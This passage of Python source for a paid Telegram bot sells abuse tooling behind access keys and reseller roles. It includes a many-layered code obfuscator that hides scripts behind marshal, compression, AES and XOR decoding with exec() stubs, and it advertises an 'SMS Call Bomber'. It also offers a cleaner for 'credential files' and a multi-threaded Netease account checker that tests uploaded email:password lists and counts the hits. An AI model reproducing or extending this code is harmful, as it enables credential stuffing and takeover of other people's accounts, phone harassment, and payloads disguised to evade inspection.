                    temp_data = lzma.decompress(temp_data)
                    temp_data = zlib.decompress(temp_data)

                    temp_data = zlib.compress(temp_data)
                    temp_data = lzma.compress(temp_data)
                    temp_data = aes_encrypt(temp_data)
                    final_output_data = base64.b64encode(temp_data)

            elif method == 44:
                if iteration == 0:
                    xor_key = os.urandom(32)
                    xor_key_for_decoder = base64.b64encode(xor_key)
                else:
                    xor_key = base64.b64decode(xor_key_for_decoder)

                def xor_encrypt_inner(data_bytes, key_bytes):
                    return bytes([b ^ key_bytes[idx % len(key_bytes)] for idx, b in enumerate(data_bytes)])
                
                temp_data = zlib.compress(current_data_for_iteration)
                temp_data = lzma.compress(temp_data)
                temp_data = gzip.compress(temp_data)
                temp_data = xor_encrypt_inner(temp_data, xor_key)
                temp_data = aes_encrypt(temp_data)
                final_output_data = base64.b64encode(temp_data)
            
            else:
                raise ValueError(f"Invalid or unhandled method number for iteration {iteration+1}: {method}")

        except Exception as e:
            logging.error(f"Error during encryption step (method {method}, iteration {iteration+1}): {e}")
            raise

    await asyncio.sleep(0.1)

    if method == 44:
        return (final_output_data, xor_key_for_decoder)
    return final_output_data

def generate_decoder_stub(method, aes_key_bytes=None, xor_key_encoded=None):
    aes_key_str_repr = repr(aes_key_bytes) if aes_key_bytes else repr(b'')

    if method == 1:
        return "import marshal\nexec(marshal.loads({}))"
    elif method == 2:
        return "import zlib\nexec(zlib.decompress({}).decode())"
    elif method == 3:
        return "import base64\nexec(base64.b16decode({}).decode())"
    elif method == 4:
        return "import base64\nexec(base64.b32decode({}).decode())"
    elif method == 5:
        return "import base64\nexec(base64.b64decode({}).decode())"
    elif method == 6:
        return "import lzma\nexec(lzma.decompress({}).decode())"
    elif method == 7:
        return "import gzip\nexec(gzip.decompress({}).decode())"
    elif method == 8:
        return "import zlib, base64\nexec(zlib.decompress(base64.b16decode({})).decode())"
    elif method == 9:
        return "import zlib, base64\nexec(zlib.decompress(base64.b32decode({})).decode())"
    elif method == 10:
        return "import zlib, base64\nexec(zlib.decompress(base64.b64decode({})).decode())"
    elif method == 11:
        return "import gzip, base64\nexec(gzip.decompress(base64.b16decode({})).decode())"
    elif method == 12:
        return "import gzip, base64\nexec(gzip.decompress(base64.b32decode({})).decode())"
    elif method == 13:
        return "import gzip, base64\nexec(gzip.decompress(base64.b64decode({})).decode())"
    elif method == 14:
        return "import lzma, base64\nexec(lzma.decompress(base64.b16decode({})).decode())"
    elif method == 15:
        return "import lzma, base64\nexec(lzma.decompress(base64.b32decode({})).decode())"
    elif method == 16:
        return "import lzma, base64\nexec(lzma.decompress(base64.b64decode({})).decode())"
    elif method == 17:
        return "import marshal, zlib\nexec(marshal.loads(zlib.decompress({})))"
    elif method == 18:
        return "import marshal, gzip\nexec(marshal.loads(gzip.decompress({})))"
    elif method == 19:
        return "import marshal, lzma\nexec(marshal.loads(lzma.decompress({})))"
    elif method == 20:
        return "import marshal, base64\nexec(marshal.loads(base64.b16decode({})))"
    elif method == 21:
        return "import marshal, base64\nexec(marshal.loads(base64.b32decode({})))"
    elif method == 22:
        return "import marshal, base64\nexec(marshal.loads(base64.b64decode({})))"
    elif method == 23:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b16decode({}))))"
    elif method == 24:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b32decode({}))))"
    elif method == 25:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b64decode({}))))"
    elif method == 26:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b16decode({}))))"
    elif method == 27:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b32decode({}))))"
    elif method == 28:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b64decode({}))))"
    elif method == 29:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b16decode({}))))"
    elif method == 30:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b32decode({}))))"
    elif method == 31:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b64decode({}))))"
    elif method == 32:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b16decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 33:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b32decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 34:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b64decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 35:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b16decode(data)
data = gzip.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 36:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b32decode(data)
data = gzip.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 37:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b64decode(data)
data = gzip.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 38:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b16decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 39:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b32decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 40:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b64decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 41:
        return "import base64\nexec(base64.b64decode({}).decode())"
    elif method == 42:
        return f"""
import marshal, zlib, lzma, base64, hashlib
from Crypto.Cipher import AES

AES_KEY = {aes_key_str_repr}

def aes_decrypt(data):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

data = {{0}}
data = base64.b64decode(data)
data = aes_decrypt(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 44:
        return f"""
import marshal, zlib, lzma, gzip, base64, hashlib
from Crypto.Cipher import AES

AES_KEY = {aes_key_str_repr}
XOR_KEY = base64.b64decode({repr(xor_key_encoded)})

def xor_decrypt(data, key):
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def aes_decrypt(data):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

data = {{0}}
data = base64.b64decode(data)
data = aes_decrypt(data)
data = xor_decrypt(data, XOR_KEY)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    else:
        raise ValueError("Invalid method!")

ENCRYPTION_METHODS_DISPLAY = {
    1: "Marshal Only", 2: "Zlib Only", 3: "Base16 Only", 4: "Base32 Only", 5: "Base64 Only",
    6: "Lzma Only", 7: "Gzip Only", 8: "Zlib + Base16", 9: "Zlib + Base32", 10: "Zlib + Base64",
    11: "Gzip + Base16", 12: "Gzip + Base32", 13: "Gzip + Base64", 14: "Lzma + Base16",
    15: "Lzma + Base32", 16: "Lzma + Base64", 17: "Marshal + Zlib", 18: "Marshal + Gzip",
    19: "Marshal + Lzma", 20: "Marshal + Base16", 21: "Marshal + Base32", 22: "Marshal + Base64",
    23: "Marshal + Zlib + B16", 24: "Marshal + Zlib + B32", 25: "Marshal + Zlib + B64",
    26: "Marshal + Lzma + B16", 27: "Marshal + Lzma + B32", 28: "Marshal + Lzma + B64",
    29: "Marshal + Gzip + B16", 30: "Marshal + Gzip + B32", 31: "Marshal + Gzip + B64",
    32: "Marshal + Zlib + Lzma + B16", 33: "Marshal + Zlib + Lzma + B32", 34: "Marshal + Zlib + Lzma + B64",
    35: "Marshal + Zlib + Gzip + B16", 36: "Marshal + Zlib + Gzip + B32", 37: "Marshal + Zlib + Gzip + B64",
    38: "Marshal + Zlib + Lzma + Gzip + B16", 39: "Marshal + Zlib + Lzma + Gzip + B32",
    40: "Marshal + Zlib + Lzma + Gzip + B64", 41: "Simple Encoder",
    42: "Strong Encoder (AES + Marshal + Zlib + Lzma + B64)",
    44: "Ultra Strong Encoder (AES + Marshal + Zlib + Lzma + Gzip + B64 + XOR)",
}

ENCRYPTION_METHODS_PER_PAGE = 8

def build_encryption_keyboard(page: int = 0):
    keyboard = []
    
    all_method_keys = sorted([k for k in ENCRYPTION_METHODS_DISPLAY.keys() if k != 43])
    total_methods = len(all_method_keys)
    
    start_index = page * ENCRYPTION_METHODS_PER_PAGE
    end_index = start_index + ENCRYPTION_METHODS_PER_PAGE

    current_page_methods = all_method_keys[start_index:end_index]

    for method_num in current_page_methods:
        button_text = ENCRYPTION_METHODS_DISPLAY[method_num]
        callback_data = f"enc_method_{method_num}"
        keyboard.append([InlineKeyboardButton(f"✨ {method_num}. {button_text}", callback_data=callback_data)])
    
    navigation_row = []
    if page > 0:
        navigation_row.append(InlineKeyboardButton("⬅️ ᴘʀᴇᴠɪᴏᴜs", callback_data=f"enc_page_{page - 1}"))
    
    total_pages = (total_methods + ENCRYPTION_METHODS_PER_PAGE - 1) // ENCRYPTION_METHODS_PER_PAGE
    navigation_row.append(InlineKeyboardButton(f"Page {page + 1}/{total_pages}", callback_data="enc_current_page_noop"))
    
    if end_index < total_methods:
        navigation_row.append(InlineKeyboardButton("➡️ ɴᴇxᴛ", callback_data=f"enc_page_{page + 1}"))
    
    if navigation_row:
        keyboard.append(navigation_row)

    keyboard.append([InlineKeyboardButton("❌ Cancel Encryption", callback_data="cancel_encryption_conv")])
    
    return InlineKeyboardMarkup(keyboard)

SELECTING_ENC_METHOD, SELECTING_ENC_COUNT, UPLOADING_ENC_FILE = range(3)

# ========== LOGGING SETUP ==========
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('ultimate_bot.log'),
        logging.StreamHandler()
    ]
)

# ========== DATA MANAGEMENT FUNCTIONS ==========
def load_existing_data():
    global USER_ACCESS, ACCESS_KEYS, USED_KEYS, USER_STATS, USER_ROLES
    
    if os.path.exists(ACCESS_FILE):
        try:
            with open(ACCESS_FILE, "r") as f:
                data = json.load(f)
                
                if "user_roles" in data:
                    USER_ROLES.update({int(k): v for k, v in data["user_roles"].items()})
                
                if "users" in data:
                    for user in data["users"]:
                        user_id = user["user_id"]
                        if user["access_expires"] is None:
                            USER_ACCESS[user_id] = None
                        else:
                            expire_date = datetime.datetime.fromisoformat(user["access_expires"].replace('Z', '+00:00'))
                            USER_ACCESS[user_id] = expire_date.timestamp()
                        
                        USER_STATS[user_id] = {"generations": user.get("generations", 0), "last_active": user.get("last_active")}
                        if user_id not in USER_ROLES:
                            USER_ROLES[user_id] = user.get("role", "user")
                else:
                    USER_ACCESS = {int(k): (v if v is None else float(v)) for k, v in data.get("user_access", {}).items()}
                    USER_STATS = {int(k): v for k, v in data.get("user_stats", {}).items()}
                    ACCESS_KEYS = data.get("access_keys", {})
                    USED_KEYS = set(data.get("used_keys", []))
                    for uid in USER_ACCESS.keys():
                        if uid == ADMIN_ID:
                            USER_ROLES[uid] = "owner"
                        elif uid not in USER_ROLES:
                            USER_ROLES[uid] = "user"

            logging.info(f"Loaded {len(USER_ACCESS)} existing users from access.json")
        except Exception as e:
            logging.error(f"Error loading access.json: {e}")
    
    if os.path.exists(KEYS_FILE):
        try:
            with open(KEYS_FILE, "r") as f:
                data = json.load(f)
                if "keys" in data:
                    for key_data in data["keys"]:
                        key = key_data["key"]
                        if not key_data.get("used", False):
                            ACCESS_KEYS[key] = {
                                "expires_at": None,
                                "days": key_data.get("days", 30),
                                "created_by": key_data.get("created_by", ADMIN_ID)
                            }
                        else:
                            USED_KEYS.add(key)
            logging.info(f"Loaded {len(ACCESS_KEYS)} available keys from keys.json")
        except Exception as e:
            logging.error(f"Error loading keys.json: {e}")

    USER_ROLES[ADMIN_ID] = "owner"
    logging.info(f"Loaded {len(USER_ROLES)} user roles.")

def save_access():
    users_data = []
    for user_id, access_timestamp in USER_ACCESS.items():
        expires_str = datetime.datetime.fromtimestamp(access_timestamp).isoformat() + 'Z' if access_timestamp is not None else None
        users_data.append({
            "user_id": user_id,
            "access_expires": expires_str,
            "generations": USER_STATS.get(user_id, {}).get("generations", 0),
            "last_active": USER_STATS.get(user_id, {}).get("last_active"),
            "role": USER_ROLES.get(user_id, "user")
        })

    data = {
        "users": users_data,
        "access_keys": ACCESS_KEYS,
        "used_keys": list(USED_KEYS),
        "user_roles": {str(k): v for k, v in USER_ROLES.items()}
    }
    
    with open(ACCESS_FILE, "w") as f:
        json.dump(data, f, indent=2)

def has_access(user_id):
    if user_id == ADMIN_ID:
        return True
    
    if MAINTENANCE_MODE:
        return False

    if user_id not in USER_ACCESS:
        return False
    if USER_ACCESS[user_id] is None:
        return True
    return USER_ACCESS[user_id] > datetime.datetime.now().timestamp()

def has_role(user_id: int, required_role: str) -> bool:
    return USER_ROLES.get(user_id) == required_role

def is_at_least_role(user_id: int, min_role: str) -> bool:
    role_hierarchy = {"user": 0, "reseller": 1, "owner": 2}
    user_role_level = role_hierarchy.get(USER_ROLES.get(user_id, "user"), 0)
    min_role_level = role_hierarchy.get(min_role, 0)
    return user_role_level >= min_role_level

def get_database_stats():
    stats = {}
    total_lines = 0
    
    for db_name, file_path in DATABASE_FILES.items():
        try:
            if os.path.exists(file_path):
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    line_count = sum(1 for line in f if line.strip())
                stats[db_name] = line_count
                total_lines += line_count
            else:
                stats[db_name] = 0
        except Exception as e:
            logging.error(f"Error reading {file_path}: {e}")
            stats[db_name] = 0
    
    return stats, total_lines

async def delete_generated_file(file_path):
    try:
        await asyncio.sleep(300)  # 5 minutes
        if os.path.exists(file_path):
            os.remove(file_path)
            logging.info(f"Deleted generated file: {file_path}")
    except Exception as e:
        logging.error(f"Error deleting file {file_path}: {e}")

# ========== MAIN BOT FUNCTIONS ==========
async def start(update: Update, context: CallbackContext, edit_message_id: Optional[int] = None):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("Start function called with no effective message.")
        return

    user = update.message.from_user if update.message else update.callback_query.from_user if update.callback_query else None
    if not user:
        logging.warning("Start function called with no effective user.")
        return
        
    user_id = user.id
    
    if user_id not in USER_ROLES:
        USER_ROLES[user_id] = "user"
        save_access()
    
    if user_id not in USER_STATS:
        USER_STATS[user_id] = {"generations": 0, "last_active": None}
    USER_STATS[user_id]["last_active"] = datetime.datetime.now().isoformat()
    save_access()

    inline_keyboard_layout = []
    welcome_msg = ""

    if is_at_least_role(user_id, "owner"):
        inline_keyboard_layout = [
            [InlineKeyboardButton("📂 ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs", callback_data="show_generate_menu"),
             InlineKeyboardButton("📊 ᴍʏ sᴛᴀᴛɪsᴛɪᴄs", callback_data="show_stats")],
            [InlineKeyboardButton("💡 ᴜsᴇ ᴀᴄᴄᴇss ᴋᴇʏ", callback_data="prompt_key"),
             InlineKeyboardButton("🔐 ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛᴏʀ", callback_data="start_encryption")],
            [InlineKeyboardButton("🛠️ ᴜʟʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ", callback_data="url_duplicate_remover")],
            [InlineKeyboardButton("💣 sᴍs ᴄᴀʟʟ ʙᴏᴍʙᴇʀ", callback_data="sms_bomber_menu")],
            [InlineKeyboardButton("🔍 ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀs", callback_data="checker_tools_menu")],
            [InlineKeyboardButton("👑 ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", callback_data="show_admin_panel")],
            [InlineKeyboardButton("📣 sᴇɴᴅ ᴀɴɴᴏᴜɴᴄᴇᴍᴇɴᴛ", callback_data="admin_announce"),
             InlineKeyboardButton("🔴 ʀᴇᴠᴏᴋᴇ ᴀᴄᴄᴇss", callback_data="admin_revoke")],
            [InlineKeyboardButton("📋 ᴜsᴇʀ ʟɪsᴛs", callback_data="admin_users"),
             InlineKeyboardButton("💾 ᴅᴀᴛᴀʙᴀsᴇ sᴛᴀᴛᴜs", callback_data="show_db_status")],
            [InlineKeyboardButton("🗑️ ᴅᴇʟᴇᴛᴇ sɪɴɢʟᴇ ᴋᴇʏ", callback_data="admin_delete_single_key")],
            [InlineKeyboardButton("🛠️ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ (ᴏɴ/ᴏғғ)", callback_data="show_maintenance_options")],
            [InlineKeyboardButton("👥 ᴍᴀɴᴀɢᴇ ʀᴏʟᴇs", callback_data="admin_manage_roles")],
            [InlineKeyboardButton("💬 ғᴇᴇᴅʙᴀᴄᴋ ʜᴇʀᴇ", callback_data="prompt_feedback")]
        ]
        welcome_msg = (
            f"👑 **Welcome, {user.first_name}! You're the Boss!**\n\n"
            "✨ *Admin Commands at Your Fingertips:*\n"
            "• **👑 Admin Panel**: Full control, ultimate power.\n"
            "• **🔑 Generate Key**: Create access keys for new users.\n"
            "• **📣 Send Announcement**: Broadcast messages to all bot users.\n"
            "• **🔴 Revoke Access**: Manage who has access.\n"
            "• **📋 User List**: View all registered users.\n"
            "• **💾 Database Status**: Check the health and content of our databases.\n"
            "• **🗑️ Delete Single Key**: Remove specific access keys.\n"
            "• **🛠️ Maintenance Mode**: Toggle bot accessibility for everyone else.\n"
            "• **👥 Manage Roles**: Assign or change user roles.\n"
            "• **🔐 Python Encryptor**: Secure your Python scripts with powerful encryption!\n"
            "• **🛠️ URL & Duplicate Remover**: Remove URLs and duplicates from credential files.\n"
            "• **💣 SMS Call Bomber**: Advanced SMS and call bombing tool.\n"
            "• **🔍 Account Checkers**: Netease and Roblox account checking tools.\n"
            "• **💬 Feedback**: Send your thoughts directly to the developer.\n\n"
            "🚀 *Key Features*: Auto-Delete functionality & Real-time Statistics."
        )
    elif is_at_least_role(user_id, "reseller"):
         inline_keyboard_layout = [
            [InlineKeyboardButton("📂 ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs", callback_data="show_generate_menu"),
             InlineKeyboardButton("📊 ᴍʏ sᴛᴀᴛɪsᴛɪᴄs", callback_data="show_stats")],
            [InlineKeyboardButton("🧬 ᴜsᴇ ᴀᴄᴄᴇss ᴋᴇʏ", callback_data="prompt_key"),
             InlineKeyboardButton("⚙️ ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛᴏʀ", callback_data="start_encryption")],
            [InlineKeyboardButton("🛠️ ᴜʀʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ", callback_data="url_duplicate_remover")],
            [InlineKeyboardButton("💣 sᴍs ᴄᴀʟʟ ʙᴏᴍʙᴇʀ", callback_data="sms_bomber_menu")],
            [InlineKeyboardButton("🔍 ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀs", callback_data="checker_tools_menu")],
            [InlineKeyboardButton("🔑 ɢᴇɴᴇʀᴀᴛᴇ ᴋᴇʏ", callback_data="admin_gen_key")],
            [InlineKeyboardButton("📋 ᴍʏ ʀᴇғᴇʀʀᴀʟ sᴛᴀᴛs", callback_data="reseller_stats")],
            [InlineKeyboardButton("ℹ️ ʜᴇʟᴘ & ɪɴғᴏ", callback_data="show_help")],
            [InlineKeyboardButton("💬 ғᴇᴇᴅʙᴀᴄᴋ ʜᴇʀᴇ", callback_data="prompt_feedback")]
        ]
         access_status = "✅ Active" if has_access(user_id) else "❌ No Access"
         welcome_msg = (
            f"👋 **Greetings, {user.first_name}! Welcome to {BOT_DISPLAY_NAME}!**\n\n"
            f"🔐 *Your Access Status*: **{access_status}**\n"
            f"🌟 *Your Role*: **Reseller**\n\n"
            "✨ *Your Available Commands:*\n"
            "• **📂 Generate Files**: Access premium database generation.\n"
            "• **♨️ Use Access Key**: Activate new premium keys.\n"
            "• **📊 My Statistics**: View your personal usage stats.\n"
            "• **🔑 Generate Key**: Create new access keys for your customers.\n"
            "• **🔐 Python Encryptor**: Secure your Python scripts with powerful encryption!\n"
            "• **🛠️ URL & Duplicate Remover**: Remove URLs and duplicates from credential files.\n"
            "• **💣 SMS Call Bomber**: Advanced SMS and call bombing tool.\n"
            "• **🔍 Account Checkers**: Netease and Roblox account checking tools.\n"
            "• **📋 My Referral Stats**: Track your key activations. (Coming Soon!)\n"
            "• **💬 Feedback**: Share your ideas or report issues.\n"
            "• **ℹ️ Help & Info**: Find answers to your questions.\n\n"
            "For any assistance, please contact: @cluddydumpy"
        )

    else:
        if MAINTENANCE_MODE:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴡᴇ'ʟʟ ʙᴇ ʙᴀᴄᴋ ᴏɴʟɪɴᴇ sʜᴏʀᴛʟʏ!",
                parse_mode="Markdown"
            )
            return

        inline_keyboard_layout = [
            [InlineKeyboardButton("📂 ɢᴇɴᴇʀᴀᴛᴇ ғɪʟᴇs", callback_data="show_generate_menu"),
             InlineKeyboardButton("📊 ᴍʏ sᴛᴀᴛɪsᴛɪᴄs", callback_data="show_stats")],
            [InlineKeyboardButton("🧬 ᴜsᴇ ᴀᴄᴄᴇss ᴋᴇʏ", callback_data="prompt_key"),
             InlineKeyboardButton("⚙️ ᴘʏᴛʜᴏɴ ᴇɴᴄʀʏᴘᴛᴏʀ", callback_data="start_encryption")],
            [InlineKeyboardButton("🛠️ ᴜʀʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ", callback_data="url_duplicate_remover")],
            [InlineKeyboardButton("💣 sᴍs ᴄᴀʟʟ ʙᴏᴍʙᴇʀ", callback_data="sms_bomber_menu")],
            [InlineKeyboardButton("🔍 ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀs", callback_data="checker_tools_menu")],
            [InlineKeyboardButton("ℹ️ ʜᴇʟᴘ & ɪɴғᴏ", callback_data="show_help")],
            [InlineKeyboardButton("💬 ғᴇᴇᴅʙᴀᴄᴋ ʜᴇʀᴇ", callback_data="prompt_feedback")]
        ]
        
        access_status = "✅ Active" if has_access(user_id) else "❌ No Access"
        welcome_msg = (
            f"👋 **Hello, {user.first_name}! Welcome to {BOT_DISPLAY_NAME}!**\n\n"
            f"🔐 *Your Access Status*: **{access_status}**\n\n"
            "✨ *Your Available Commands:*\n"
            "• **📂 Generate Files**: Access powerful database generation.\n"
            "• **🔍 Search Database**: Find specific data within our databases. (Coming Soon!)\n"
            "• **♨️ Use Access Key**: Activate your premium membership.\n"
            "• **📊 My Statistics**: Track your usage and progress.\n"
            "• **🔐 Python Encryptor**: Secure your Python scripts with powerful encryption!\n"
            "• **🛠️ URL & Duplicate Remover**: Remove URLs and duplicates from credential files.\n"
            "• **💣 SMS Call Bomber**: Advanced SMS and call bombing tool.\n"
            "• **🔍 Account Checkers**: Netease and Roblox account checking tools.\n"
            "• **💬 Feedback**: Send your suggestions or report problems.\n"
            "• **ℹ️ Help & Info**: Get assistance and learn more about the bot.\n\n"
            "Need premium access? Contact: @cluddydumpy"
        )
    
    inline_reply_markup = InlineKeyboardMarkup(inline_keyboard_layout)

    try:
        temp_message_for_removal = await current_message.reply_text("Initializing Bot Interface...", reply_markup=ReplyKeyboardRemove())
        await temp_message_for_removal.delete()
    except Exception as e:
        logging.debug(f"Could not explicitly remove reply keyboard: {e}")
    
    if edit_message_id:
        try:
            await context.bot.edit_message_text(
                chat_id=current_message.chat_id,
                message_id=edit_message_id,
                text=welcome_msg,
                reply_markup=inline_reply_markup,
                parse_mode="Markdown"
            )
        except BadRequest as e:
            logging.warning(f"Could not edit message {edit_message_id}, sending new message instead: {e}")
            await current_message.reply_text(
                welcome_msg,
                reply_markup=inline_reply_markup,
                parse_mode="Markdown"
            )
    else:
        await current_message.reply_text(
            welcome_msg,
            reply_markup=inline_reply_markup,
            parse_mode="Markdown"
        )

    logging.info(f"User {user_id} ({user.first_name}) started the bot with role: {USER_ROLES.get(user_id, 'user')}")

# ========== CHECKER TOOLS MENU ==========
async def checker_tools_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        return

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        await current_message.edit_text("🛠️ **Bot is under maintenance!**", parse_mode="Markdown")
        return

    if not has_access(user_id):
        await current_message.edit_text("🔒 **Premium access required!**", parse_mode="Markdown")
        return

    keyboard = [
        [InlineKeyboardButton("🎮 ɴᴇᴛᴇᴀsᴇ ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀ", callback_data="netease_checker")],
        [InlineKeyboardButton("👾 ʀᴏʙʟᴏx ᴜsᴇʀ ʟᴏᴏᴋᴜᴘ", callback_data="roblox_lookup")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    message_text = (
        "🔍 **Account Checker Tools** 🔍\n\n"
        "Choose a tool to check account information:\n\n"
        "• **ɴᴇᴛᴇᴀsᴇ ᴄʜᴇᴄᴋᴇʀ**: Check Netease game accounts validity\n"
        "• **ʀᴏʙʟᴏx ʟᴏᴏᴋᴜᴘ**: Get detailed Roblox user information\n\n"
        "📝 *Upload a .txt file with accounts in format*: `username:password`"
    )

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

# ========== NETease CHECKER FUNCTIONS ==========
async def netease_checker_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message
    await current_message.edit_text(
        "🎮 **ɴᴇᴛᴇᴀsᴇ ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋᴇʀ**\n\n"
        "Please upload a text file containing Netease accounts.\n\n"
        "📝 *ғᴏʀᴍᴀᴛ:* `email:password`\n\n"
        "✨ *Features:*\n"
        "• Checks account validity\n"
        "• Retrieves user information\n"
        "• Multi-threaded checking\n"
        "• Saves results to files\n\n"
        "⚠️ *Note:* Large files may take some time to process.",
        parse_mode="Markdown"
    )
    AWAITING_NETEASE_FILE.add(update.effective_user.id)

async def handle_netease_check(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id not in AWAITING_NETEASE_FILE:
        return

    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ **Please upload a .txt file!**")
        AWAITING_NETEASE_FILE.discard(user_id)
        return

    processing_msg = await update.message.reply_text("📥 **Downloading file and initializing Netease checker...**")

    try:
        file = await document.get_file()
        file_content = await file.download_as_bytearray()
        content_str = file_content.decode('utf-8', errors='ignore')
        accounts = [line.strip() for line in content_str.splitlines() if ':' in line]
        
        if not accounts:
            await processing_msg.edit_text("❌ **No valid accounts found in file!**")
            AWAITING_NETEASE_FILE.discard(user_id)
            return

        await processing_msg.edit_text(f"✅ **Loaded {len(accounts)} accounts**\n\nStarting Netease account checking...")

        checker = NeteaseGamesChecker()
        
        # Store checker progress
        CHECKING_IN_PROGRESS[user_id] = {
            'total': len(accounts),
            'checked': 0,
            'success': 0,
            'failed': 0,
            'invalid': 0,
            'errors': 0
        }
        
        results = []
        success_results = []
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            future_to_account = {executor.submit(checker.check_account, acc): acc for acc in accounts}
            
            for future in concurrent.futures.as_completed(future_to_account):
                account = future_to_account[future]
                try:
                    success, result = future.result()
                    CHECKING_IN_PROGRESS[user_id]['checked'] += 1
                    
                    if success:
                        CHECKING_IN_PROGRESS[user_id]['success'] += 1
                        success_results.append(result)
                    else:
                        if "Invalid Password" in result:
                            CHECKING_IN_PROGRESS[user_id]['invalid'] += 1
                        else:
                            CHECKING_IN_PROGRESS[user_id]['failed'] += 1
                    
                    # Update progress every 10 accounts
                    if CHECKING_IN_PROGRESS[user_id]['checked'] % 10 == 0:
                        progress = CHECKING_IN_PROGRESS[user_id]
                        await processing_msg.edit_text(
                            f"🔍 **Checking in progress...**\n\n"
                            f"📊 Progress: {progress['checked']}/{progress['total']} accounts\n"
                            f"✅ Success: {progress['success']}\n"
                            f"❌ Failed: {progress['failed']}\n"
                            f"🔐 Invalid Pass: {progress['invalid']}\n"
                            f"⚠️ Errors: {progress['errors']}",
                            parse_mode="Markdown"
                        )
                    
                except Exception as e:
                    CHECKING_IN_PROGRESS[user_id]['errors'] += 1
        
        # Create results file
        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        results_filename = f"netease_results_{timestamp}.txt"
        results_filepath = GENERATED_DIR / results_filename
        
        with open(results_filepath, 'w', encoding='utf-8') as f:
